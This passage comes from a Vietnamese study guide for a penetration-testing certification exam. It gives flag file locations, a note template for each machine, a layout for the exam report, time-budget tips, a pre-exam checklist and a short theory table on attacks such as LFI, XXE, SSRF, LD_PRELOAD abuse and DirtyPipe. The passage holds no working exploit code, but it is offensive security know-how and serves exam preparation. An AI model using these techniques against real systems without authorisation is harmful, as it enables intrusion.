| `local.txt` | `/home/<user>/local.txt` (Linux), `C:\Users\<user>\Desktop\local.txt` (Windows) | Quyền user thường |
| `proof.txt` | `/root/proof.txt` (Linux), `C:\Users\Administrator\Desktop\proof.txt` | Quyền root/SYSTEM/admin |

Ảnh chụp `proof.txt` cần thể hiện nội dung flag cùng với `ifconfig`/`ipconfig` và `whoami`/`id` trong cùng ảnh. Kiểm tra yêu cầu chính xác trong exam guide.

**Template ghi chú cho mỗi máy**

```markdown
# <TÊN MÁY> – <IP>

## Recon
- Port mở: ...
- Service/version: ...

## Foothold
- Lỗ hổng: ...
- Bước tái hiện: 1. ... 2. ... 3. ...
- Screenshot: ...

## Local.txt
- Đường dẫn: ...  Nội dung: ...  (ảnh chụp: ...)

## Privesc
- Kỹ thuật: ...
- Lệnh: ...

## Proof.txt
- Đường dẫn: ...  Nội dung: ...  (ảnh chụp: ...)

## Credential tìm được (lưu ở file riêng, không copy vào đây)
- ...

## Đã thử nhưng không được
- ...
```

**Khung báo cáo (viết bằng tiếng Anh)**

1. Executive Summary: tóm tắt ngắn cho người không kỹ thuật.
2. Methodology: Information Gathering → Service Enumeration → Initial Access → Privilege Escalation → Post-Exploitation → Active Directory (nếu có).
3. Từng máy: tóm tắt, các bước tái hiện có screenshot, flag, lệnh đã dùng, khuyến nghị khắc phục.
4. Phụ lục: code exploit đã chỉnh sửa, output quan trọng.

**Gợi ý phân bổ thời gian** (kinh nghiệm chung, không phải quy định)

- Mỗi máy standalone: 1–2 tiếng, sau đó đổi hướng nếu bí.
- AD set: dành khoảng 6–8 tiếng.
- Dành 2–3 tiếng cuối cho việc chụp ảnh và viết report.

---

## 13. Checklist trước khi thi

- [ ] VPN exam hoạt động, `ping` được target, biết IP của Kali.
- [ ] Đã test tmux, nc, python3 http.server, chisel, ligolo, proxychains.
- [ ] Đã có template ghi chú và template báo cáo.
- [ ] Đã tắt mọi chatbot/AI trong trình duyệt và ứng dụng khi thi.
- [ ] Biết cách đóng gói báo cáo PDF vào file .7z và nộp trong thời hạn.
- [ ] Đã tập ít nhất 1 mock exam đủ 24h + viết report.

---

## 14. Lý thuyết cần nhớ nhanh

| Chủ đề | Ý chính |
|---|---|
| **LFI** | Bị giới hạn bởi `open_basedir` trong PHP |
| **XXE** | Đọc file hệ thống qua entity `file://` |
| **SSRF** | Server gọi thay attacker, dễ tới 127.0.0.1 và metadata cloud |
| **CORS** | Origin bị tin nhầm có thể đọc response có credential |
| **LD_PRELOAD** | Chỉ khai thác được khi `sudo` giữ biến này (`env_keep`) |
| **DirtyPipe** | Ghi đè nội dung file chỉ đọc (CVE-2022-0847) |
| **AMSI** | Quét script ở runtime, sau khi đã giải mã |
| **Metasploit** | Viết chủ yếu bằng Ruby |
| **BloodHound** | Thu thập qua LDAP, SMB, RPC |
| **Ưu tiên khi thi** | Đọc kỹ đề, enum đủ, ghi note liên tục, kiểm tra `sudo -l` và `whoami /priv` đầu tiên |

